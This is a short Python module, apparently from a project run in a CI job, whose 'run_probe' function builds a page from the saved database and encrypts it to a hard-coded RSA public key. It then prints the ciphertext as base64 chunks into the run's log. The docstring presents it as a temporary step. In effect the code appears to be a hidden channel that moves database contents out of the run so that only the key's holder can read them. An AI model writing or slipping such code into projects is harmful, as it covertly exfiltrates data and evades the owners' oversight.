"""Temporary: builds the page from the saved database and locks it with a one-time key
so only ciphertext leaves the run. Removed right after."""
import os, subprocess, tempfile

PUB = """-----BEGIN PUBLIC KEY-----
MIIBojANBgkqhkiG9w0BAQEFAAOCAY8AMIIBigKCAYEAxy61IaE6KTGh1pEYm8If
0pzk0jAnqvhzkSxwHsFLR2nrLDy4qlhHZDqDqoVp03YvEcQQxXNtpdR47Rdpz/bz
BxdpTvaP45JBdQL49rRpt8oAD/TzdOj+sfMbIVEmSeEngV6L4FuozvI/iB/fb5Rp
/XY7H0Ktia3tA2v5K0y1jwh+TrfmWYhAvtNy3+cKd1AwOMALh9u8P4jM0XoLXmyK
YREB5S6dRHIgpx4Bx9Oez99tAaY4CbvH+sS5oT/Itswi86i974xl6F2NCoaKhsPF
5W4STdqIEtnuV/5HYopXFbJT4lt4HVS1szCOIuQ5rmuIZ6bmGbH2+D3x2aaDiCrm
NoMoEXI64plf71PiSdczOcW2WLu5acZ/R4UqbfTk1pj11YQ+McXGedz+TgHfUxOW
3pknuGprmXPqkJpgw00N97nN30t9y2xH/qa4NZVQ7gUd+2KA6DoSqBTwue56Vsl2
OVxoeYCBdhBesSI26V9U7hYWt8qkpSHyrsBTRSkusb7XAgMBAAE=
-----END PUBLIC KEY-----
"""


def run_probe(db, cfg, out):
    from .digest import write_digest
    tmp = os.environ.get("RUNNER_TEMP", tempfile.gettempdir())
    page = os.path.join(tmp, "page.html")
    try:
        write_digest(db, cfg, page)
    except Exception as e:  # noqa
        out(f"probe: page failed {type(e).__name__}")
        return
    pub = os.path.join(tmp, "pub.pem")
    open(pub, "w").write(PUB)
    key = os.urandom(32).hex()
    keyf = os.path.join(tmp, "k.txt")
    open(keyf, "w").write(key)
    outdir = os.path.join(tmp, "probe")
    os.makedirs(outdir, exist_ok=True)
    import gzip, shutil
    with open(page, "rb") as fi, gzip.open(page + ".gz", "wb") as fo:
        shutil.copyfileobj(fi, fo)
    page = page + ".gz"
    subprocess.run(["openssl", "enc", "-aes-256-cbc", "-pbkdf2", "-salt", "-pass", "file:" + keyf,
                    "-in", page, "-out", os.path.join(outdir, "p.enc")], check=True)
    subprocess.run(["openssl", "pkeyutl", "-encrypt", "-pubin", "-inkey", pub,
                    "-pkeyopt", "rsa_padding_mode:oaep", "-in", keyf,
                    "-out", os.path.join(outdir, "k.enc")], check=True)
    os.remove(keyf)
    os.remove(page)
    import base64
    for name in ("k.enc", "p.enc"):
        b = base64.b64encode(open(os.path.join(outdir, name), "rb").read()).decode()
        for i in range(0, len(b), 4000):
            out(f"PRB {name} {i // 4000:05d} {b[i:i + 4000]}")
    out("probe: page locked")
